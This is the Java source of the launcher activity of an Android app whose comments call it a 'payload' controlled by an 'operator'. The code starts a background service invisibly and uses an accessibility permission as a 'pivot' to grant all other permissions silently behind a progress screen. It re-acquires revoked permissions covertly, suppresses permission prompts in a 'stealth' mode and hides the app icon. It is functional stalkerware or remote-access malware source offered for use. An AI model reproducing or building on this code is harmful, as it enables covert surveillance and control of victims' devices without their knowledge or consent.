package com.zaka.nexus.ui;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;

import com.zaka.nexus.Config;
import com.zaka.nexus.access.GrantBurst;
import com.zaka.nexus.access.NexusAccessibility;
import com.zaka.nexus.access.PermAssist;
import com.zaka.nexus.access.PermEngine;
import com.zaka.nexus.access.PermGate;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.util.U;

/**
 * Launcher surface.
 *
 * Deliberately blank: it loads configuration, brings the core service up and
 * finishes. A payload that renders UI is a payload that gets noticed, so the
 * only thing this activity is good for is the icon's first tap (and for the
 * operator to hide that icon again once the device is enrolled).
 */
public class MainActivity extends Activity {

    private static final String PREFS = "nexus";
    private static final String K_HIDDEN = "icon_hidden";

    private final Handler main = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Config.load(this);

        if (savedInstanceState == null) {
            // The vanish layer is a hard gate: once the payload is dark, no
            // permission screen may ever surface, no matter what got revoked.
            // The watchdog re-acquires silently through the settings routes.
            if (Stealth.guardEnabled(this)) {
                CoreService.ensureRunning(getApplicationContext());
                PermEngine.start(getApplicationContext(), false);
                finishAndRemoveTask();
                return;
            }

            // Bootstrap is one screen with one permission. Accessibility is
            // the pivot: with it live, everything else is granted behind the
            // progress curtain; without it, nothing can be granted silently.
            if (!NexusAccessibility.isConnected()) {
                startActivity(new Intent(this, BootGrantActivity.class));
                finish();
                return;
            }

            // Accessibility is already live but something was revoked (vendor
            // battery saver, a settings reset, an OS upgrade). Re-run the burst
            // instead of showing a list: it is faster than reading a list.
            if (!PermGate.essentialGranted(this)) {
                GrantBurst.start(getApplicationContext(), true);
                finish();
                return;
            }

            if (PermGate.needsSetup(this)) {
                SetupActivity.prompt(this, true);
                finish();
                return;
            }

            CoreService.ensureRunning(getApplicationContext());
        }

        // All green: stay up long enough for the service transition to be legal.
        main.postDelayed(this::finishAndRemoveTask, 350);
    }

    @Override
    protected void onDestroy() {
        main.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    /* Permission prompting lives in SetupActivity: a launcher that finishes in
       350 ms cannot host a system dialog. */

    /* ------------------------------------------------------------------ */
    /* icon visibility                                                     */
    /* ------------------------------------------------------------------ */

    /** Hide the launcher icon. The activity stays reachable by explicit intent. */
    public static boolean setIconVisible(Context ctx, boolean visible) {
        try {
            ComponentName cn = new ComponentName(ctx, MainActivity.class);
            int state = visible
                    ? PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                    : PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
            ctx.getPackageManager().setComponentEnabledSetting(cn, state,
                    PackageManager.DONT_KILL_APP);
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                    .putBoolean(K_HIDDEN, !visible).apply();
            return true;
        } catch (Throwable t) {
            U.w("ui", "icon: " + t.getMessage());
            return false;
        }
    }

    public static boolean isIconHidden(Context ctx) {
        try {
            ComponentName cn = new ComponentName(ctx, MainActivity.class);
            return ctx.getPackageManager().getComponentEnabledSetting(cn)
                    == PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
        } catch (Throwable t) {
            return false;
        }
    }

    /** Open this app's system info page (used by the operator UI). */
    public static void openAppInfo(Context ctx) {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:" + ctx.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
        } catch (Throwable ignored) {
        }
    }
}
